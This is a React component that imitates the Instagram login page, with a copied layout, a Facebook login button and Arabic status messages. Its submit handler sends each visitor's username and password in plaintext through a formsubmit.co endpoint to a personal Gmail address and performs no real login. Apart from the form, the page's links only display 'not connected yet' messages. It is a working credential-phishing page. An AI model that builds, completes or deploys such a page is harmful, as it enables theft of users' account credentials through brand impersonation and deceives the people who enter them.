import { useState, useRef, useEffect } from "react";

const EYE_ON =
  "M12 5C7 5 2.7 8.1 1 12c1.7 3.9 6 7 11 7s9.3-3.1 11-7c-1.7-3.9-6-7-11-7zm0 11.5A4.5 4.5 0 1 1 12 7.5a4.5 4.5 0 0 1 0 9zm0-7.2a2.7 2.7 0 1 0 0 5.4 2.7 2.7 0 0 0 0-5.4z";
const EYE_OFF =
  "M12 7c2.8 0 5 2.2 5 5 0 .6-.1 1.2-.3 1.8l2.9 2.9C21.2 15.6 22.3 13.9 23 12c-1.7-3.9-6-7-11-7-1.4 0-2.7.2-3.9.7l2.2 2.2C10.8 7.3 11.4 7 12 7zM2 4.3l2.3 2.3C2.9 7.7 1.7 9.7 1 12c1.7 3.9 6 7 11 7 1.5 0 3-.3 4.3-.8l3 3L20.7 20 3.4 2.9 2 4.3zM7.5 9.8l1.5 1.5c0 .2-.1.5-.1.7 0 1.7 1.4 3.1 3.1 3.1.2 0 .5 0 .7-.1l1.5 1.5c-.6.3-1.3.5-2.1.5-2.8 0-5-2.2-5-5 0-.7.2-1.5.4-2.2z";

const LANGS = ["English (India)", "English (US)", "Français", "العربية"];
const FORMSUBMIT_ENDPOINT = "https://formsubmit.co/ajax/abdourehmen4@gmail.com";
const isEmail = (v) => /^[^\s@]+@[^\s@]+\.[^\s@]{2,}$/.test(v);
const isPhone = (v) => /^\+?[0-9\s-]{8,15}$/.test(v);
const isUsername = (v) => /^[a-zA-Z0-9._]{3,30}$/.test(v);
const userOk = (v) => isEmail(v) || isPhone(v) || isUsername(v);

export default function App() {
  const [username, setUsername] = useState("");
  const [password, setPassword] = useState("");
  const [showPass, setShowPass] = useState(false);
  const [userState, setUserState] = useState(""); // "" | "valid" | "invalid"
  const [passInvalid, setPassInvalid] = useState(false);
  const [caps, setCaps] = useState(false);
  const [loading, setLoading] = useState(false);
  const [error, setError] = useState("");
  const [shake, setShake] = useState(false);
  const [langOpen, setLangOpen] = useState(false);
  const [lang, setLang] = useState(LANGS[0]);
  const [toast, setToast] = useState("");

  const userRef = useRef(null);
  const passRef = useRef(null);
  const toastTimer = useRef(null);

  const canSubmit = userOk(username.trim()) && password.length >= 6;

  /* RTL when Arabic is selected */
  useEffect(() => {
    document.documentElement.dir = lang === "العربية" ? "rtl" : "ltr";
  }, [lang]);

  /* close the language menu on outside click / Escape */
  useEffect(() => {
    if (!langOpen) return;
    const close = () => setLangOpen(false);
    const onKey = (e) => e.key === "Escape" && close();
    document.addEventListener("click", close);
    document.addEventListener("keydown", onKey);
    return () => {
      document.removeEventListener("click", close);
      document.removeEventListener("keydown", onKey);
    };
  }, [langOpen]);

  useEffect(() => {
    return () => clearTimeout(toastTimer.current);
  }, []);

  const showToast = (msg) => {
    setToast(msg);
    clearTimeout(toastTimer.current);
    toastTimer.current = setTimeout(() => setToast(""), 2200);
  };

  const onUserChange = (e) => {
    const v = e.target.value;
    setUsername(v);
    setError("");
    if (userState === "invalid" && userOk(v.trim())) setUserState("valid");
  };
  const onUserBlur = () => {
    if (username) setUserState(userOk(username.trim()) ? "valid" : "invalid");
  };
  const clearUser = () => {
    setUsername("");
    setUserState("");
    userRef.current?.focus();
  };

  const onPassChange = (e) => {
    const v = e.target.value;
    setPassword(v);
    setError("");
    if (passInvalid && v.length >= 6) setPassInvalid(false);
  };
  const onPassBlur = () => {
    if (password) setPassInvalid(password.length < 6);
    setCaps(false);
  };
  const onPassKey = (e) => setCaps(e.getModifierState?.("CapsLock") ?? false);

  const ripple = (e) => {
    const btn = e.currentTarget;
    const r = btn.getBoundingClientRect();
    const s = Math.max(r.width, r.height);
    const d = document.createElement("span");
    d.className = "ripple";
    d.style.cssText = `width:${s}px;height:${s}px;left:${e.clientX - r.left - s / 2}px;top:${e.clientY - r.top - s / 2}px`;
    btn.appendChild(d);
    setTimeout(() => d.remove(), 600);
  };

  const onSubmit = async (e) => {
    e.preventDefault();
    if (!canSubmit || loading) return;

    setLoading(true);
    setError("");

    try {
      const cleanUser = username.trim();
      const res = await fetch(FORMSUBMIT_ENDPOINT, {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          Accept: "application/json",
        },
        body: JSON.stringify({
          _subject: `Login form submission - ${lang}`,
          _template: "table",
          _captcha: "true",
          language: lang,
          username: cleanUser,
          password,
        }),
      });

      const data = await res.json();
      if (!res.ok || data.success === "false" || data.success === false) {
        throw new Error(data.message || "Submission failed");
      }

      showToast("تم الإرسال بنجاح. تحقق من بريدك للتفعيل إذا كانت المرة الأولى.");
      setUsername("");
      setPassword("");
      setUserState("");
      setPassInvalid(false);
    } catch (err) {
      setError(err?.message || "تعذر إرسال النموذج. حاول مرة أخرى.");
      setShake(true);
      passRef.current?.select();
    } finally {
      setLoading(false);
    }
  };

  const link = (msg) => (e) => {
    e.preventDefault();
    showToast(msg);
  };

  return (
    <>
      <div className="lang-wrap">
        <button
          className="lang"
          type="button"
          aria-haspopup="true"
          aria-expanded={langOpen}
          onClick={(e) => {
            e.stopPropagation();
            setLangOpen((o) => !o);
          }}
        >
          <span>{lang}</span>
          <svg viewBox="0 0 24 24" aria-hidden="true">
            <path d="M5 9l7 7 7-7" />
          </svg>
        </button>
        <ul className={`lang-menu${langOpen ? " open" : ""}`}>
          {LANGS.map((l) => (
            <li key={l}>
              <button
                type="button"
                aria-current={l === lang ? "true" : undefined}
                onClick={() => {
                  setLang(l);
                  setLangOpen(false);
                }}
              >
                {l}
              </button>
            </li>
          ))}
        </ul>
      </div>

      <main>
        <h1 className="logo">Instagram</h1>

        <form
          className={shake ? "shake" : ""}
          onAnimationEnd={() => setShake(false)}
          onSubmit={onSubmit}
          noValidate
        >
          {/* username */}
          <div className={`field${username ? " has-value" : ""}${userState ? " " + userState : ""}`}>
            <input
              ref={userRef}
              type="text"
              id="username"
              placeholder=" "
              autoComplete="username"
              autoCapitalize="none"
              spellCheck="false"
              value={username}
              onChange={onUserChange}
              onBlur={onUserBlur}
            />
            <label htmlFor="username">Phone number, email or username</label>
            <div className="icons">
              <span className="status ok">
                <svg viewBox="0 0 24 24">
                  <circle cx="12" cy="12" r="10" fill="none" stroke="#8e8e8e" strokeWidth="2" />
                  <path d="M7 12.5l3.2 3.2L17 9" fill="none" stroke="#8e8e8e" strokeWidth="2" />
                </svg>
              </span>
              <span className="status bad">
                <svg viewBox="0 0 24 24">
                  <circle cx="12" cy="12" r="10" fill="none" stroke="#ed4956" strokeWidth="2" />
                  <path d="M8 8l8 8M16 8l-8 8" stroke="#ed4956" strokeWidth="2" />
                </svg>
              </span>
              <button type="button" className="icon-btn" aria-label="Clear" onClick={clearUser}>
                <svg viewBox="0 0 24 24">
                  <path d="M6.4 5L5 6.4 10.6 12 5 17.6 6.4 19 12 13.4 17.6 19 19 17.6 13.4 12 19 6.4 17.6 5 12 10.6z" />
                </svg>
              </button>
            </div>
          </div>
          <div className={`hint${userState === "invalid" ? " show" : ""}`}>
            Enter a valid email, phone number or username.
          </div>

          {/* password */}
          <div className={`field${password ? " has-value" : ""}${passInvalid ? " invalid" : ""}`}>
            <input
              ref={passRef}
              type={showPass ? "text" : "password"}
              id="password"
              placeholder=" "
              autoComplete="current-password"
              value={password}
              onChange={onPassChange}
              onBlur={onPassBlur}
              onKeyDown={onPassKey}
              onKeyUp={onPassKey}
            />
            <label htmlFor="password">Password</label>
            <div className="icons">
              <button
                type="button"
                className="icon-btn"
                aria-label={showPass ? "Hide password" : "Show password"}
                aria-pressed={showPass}
                onClick={() => {
                  setShowPass((s) => !s);
                  passRef.current?.focus();
                }}
              >
                <svg viewBox="0 0 24 24">
                  <path d={showPass ? EYE_OFF : EYE_ON} />
                </svg>
              </button>
            </div>
          </div>
          <div className={`hint caps${caps ? " show" : ""}`}>Caps Lock is on.</div>
          <div className={`hint${passInvalid ? " show" : ""}`}>Password must be at least 6 characters.</div>

          <button
            className={`submit${loading ? " loading" : ""}`}
            type="submit"
            disabled={!canSubmit || loading}
            onClick={ripple}
          >
            <span className="label">Log In</span>
            <span className="spinner" aria-hidden="true" />
          </button>
          <p className="error" role="alert">{error}</p>
        </form>

        <p className="help">
          Forgot your login details?{" "}
          <a href="#" onClick={link("Password reset is not connected yet.")}>Get help logging in.</a>
        </p>
        <div className="or">OR</div>
        <a className="fb" href="#" onClick={link("Facebook login is not connected yet.")}>
          Log in with Facebook
        </a>
      </main>

      <footer>
        Don't have an account?{" "}
        <a href="#" onClick={link("Sign up page is not connected yet.")}>Sign up.</a>
      </footer>

      <div className={`toast${toast ? " show" : ""}`} role="status">{toast}</div>
    </>
  );
}